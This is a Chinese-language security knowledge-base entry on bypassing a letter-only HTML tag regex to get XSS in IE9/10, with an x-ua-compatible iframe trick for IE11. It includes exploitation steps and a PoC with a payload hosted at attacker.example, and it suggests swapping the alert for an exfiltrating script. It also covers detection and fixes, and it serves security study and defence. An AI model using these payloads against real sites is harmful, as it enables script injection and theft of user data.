---
id: web-generic-xss-tag-regex-letter-filter-bypass-ie-contenteditable-onresize
title: 标签过滤正则 /<[a-zA-Z]/ 只看字母开头的标签：<% / <! / <? / </ 都能绕过，IE9/10 下 <% contenteditable onresize=alert(document.domain)> 无交互执行；父页 x-ua-compatible IE=9 让跨域 iframe 继承旧文档模式
type: scenario
domain: web
path: web/generic/xss
technique: tag-regex-letter-filter-bypass-ie-contenteditable-onresize-x-ua-compatible
tags:
- xss
- ie
- html-parser
- filter-bypass
- contenteditable
- onresize
- x-ua-compatible
- legacy-browser
- iframe
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T07:01:13+08:00'
  notes: 已对照原文核对：/<[a-zA-Z]/ 过滤、<% contenteditable onresize 的 payload、IE9/10 触发与父页 x-ua-compatible IE=9 让 iframe 继承旧文档模式均与原文一致；外链图未本地化
url: /docs/web/generic/xss/web-generic-xss-tag-regex-letter-filter-bypass-ie-contenteditable-onresize/
draft: false
kb_aliases:
- <% 标签 XSS
- contenteditable onresize XSS
- x-ua-compatible 继承
- iframe 继承兼容模式
- 标签正则绕过 IE
- IE9 IE10 vector
---

## 一句话结论

服务端用 `preg_match('/<[a-zA-Z]/', $content)` 判断是否含 HTML 标签并拦截时，只要标签开头不是字母就能绕过：HTML 词法里 `<` 后跟 `!`、`/`、`?` 仍是标签/注释类 token；而 IE9/10 还把 `<% ...>`（`<` 后跟 `%` 的怪标签）当元素解析，配 `contenteditable` + `onresize` 可无交互执行脚本（`<% contenteditable onresize=alert(document.domain)>`）。若目标页在 IE11 等环境下不认这个旧特性，攻击者页放 `<meta http-equiv="x-ua-compatible" content="IE=9">` 再用 iframe 嵌目标——原文指出 iframe 内页面即使跨域也会继承父窗口的兼容模式，从而把 IE 旧文档模式的特性“复活”。

## 原理

- **过滤规则**：`$rule = "/<[a-zA-Z]/"; if (preg_match($rule, $content)) { echo "XSS Detected!"; } else { echo $content; }`——只检测“`<` 后紧跟字母”的标签开头。
- **HTML 词法差异**：`<` 之后不只有字母开头的标签：`<!`（注释/DOCTYPE）、`</`（结束标签）、`<?`（处理指令/伪注释）都属于标签类 token；`<%` 在 IE 的旧解析器里同样被当成一个标签（“怪标签”），其属性照常解析（原文引 HTML5 词法 spec：`0x3C 0x21`、`0x3C 0x2F`、`0x3C 0x3F` 都是标签）。
- **IE9/10 的无交互 vector**：`<% contenteditable onresize=alert(document.domain)>`——IE9/10 把它当元素解析，`contenteditable` 元素在尺寸变化时触发 `onresize`，不需要用户交互即执行 `alert`。
- **兼容模式继承**：直接在现代 IE11 打开可能不认 `<%`；在父页 `<meta http-equiv="x-ua-compatible" content="IE=9">` 下用 `<iframe>` 嵌目标页面，IE11 会按 IE9 文档模式解析该 iframe（原文强调：iframe 内页面与父窗口即便不同域，也会继承父窗口的兼容模式）。
- **回显链**：目标页用 `url` 参数抓取攻击者托管的纯文本文件并 `echo`（过滤只测 `/<[a-zA-Z]/`），故放行。

## 触发条件

- 服务端把不可信内容输出到 HTML 前只用 `/<[a-zA-Z]/` 这类“字母开头标签”正则自检。
- 目标浏览器是 IE9/10；或 IE11 且攻击者能用带 `x-ua-compatible IE=9` 的父页 iframe 目标（继承旧文档模式）。
- 存在回显点（或把 `url` 抓取后输出的 SSRF 型回显）可送达 payload。
- 无 HTML 实体编码/白名单清洗。

## 利用步骤

1. 准备纯文本 payload 文件 `8.txt`：`<% contenteditable onresize=alert(document.domain)>`。
2. 让目标页面抓取并回显它：`xss8.php?url=http://attacker.example/8.txt`——`/<[a-zA-Z]/` 不匹配，内容原样输出。
3. 用 IE9/10 直接打开该 URL 看 `onresize` 是否触发；IE11 下构造带 `<meta http-equiv=x-ua-compatible content=IE=9>` 的父页并 iframe 目标 URL（原文 8.html）。
4. 也可试 `<?`、`<!`、`</` 开头的标签是否被放行（`<` 后非字母）。
5. 把 payload 换成外带脚本。

## PoC

```text
<% contenteditable onresize=alert(document.domain)>
```

```html
<meta http-equiv=x-ua-compatible content=IE=9>
<iframe id=x src="http://target.example/xss8.php?url=http://attacker.example/8.txt"></iframe>
```

```text
# 直接访问（IE9/10）：
http://target.example/xss8.php?url=http://attacker.example/8.txt
```

## 变体与关联

- 变体：`<` 后接 `!`、`/`、`?` 的标签同样能骗过只看字母的规则（注释、结束标签、`<?` 处理指令）；与 `[[web-generic-xss-tag-regex-html-tokenizer-bypass]]` 的“省略 > 的未闭合标签、`</style >`、换行拆 on=”同属正则与 HTML 词法差异。
- 相关：`[[web-generic-xss-ie-mshtml-jscript9-decode-boundary-inline-event-wrapper]]`（IE 解析差异）；`[[web-generic-xss-custom-tag-tabindex-anchor-onfocus-bypass]]`（自定义标签 + 自动聚焦）。
- 边界：正则改成白名单/实体化输出后不成立；现代 Chrome/Firefox 不解析 `<%`；IE11 需继承旧文档模式，且补丁版本可能已修。

## 检测与防御

- 修复：不要用“匹配标签开头字母”的正则当防护；输出用 `htmlspecialchars(..., ENT_QUOTES, 'UTF-8')` 或白名单 sanitizer。
- 响应加 `X-Content-Type-Options: nosniff`；SSRF 抓取的用户内容不要在本域回显。
- 检测：请求/内容中出现 `<%`、`<!`、`<?`、`</` 开头的串；用户可注入 `<meta http-equiv=x-ua-compatible>` 时告警。
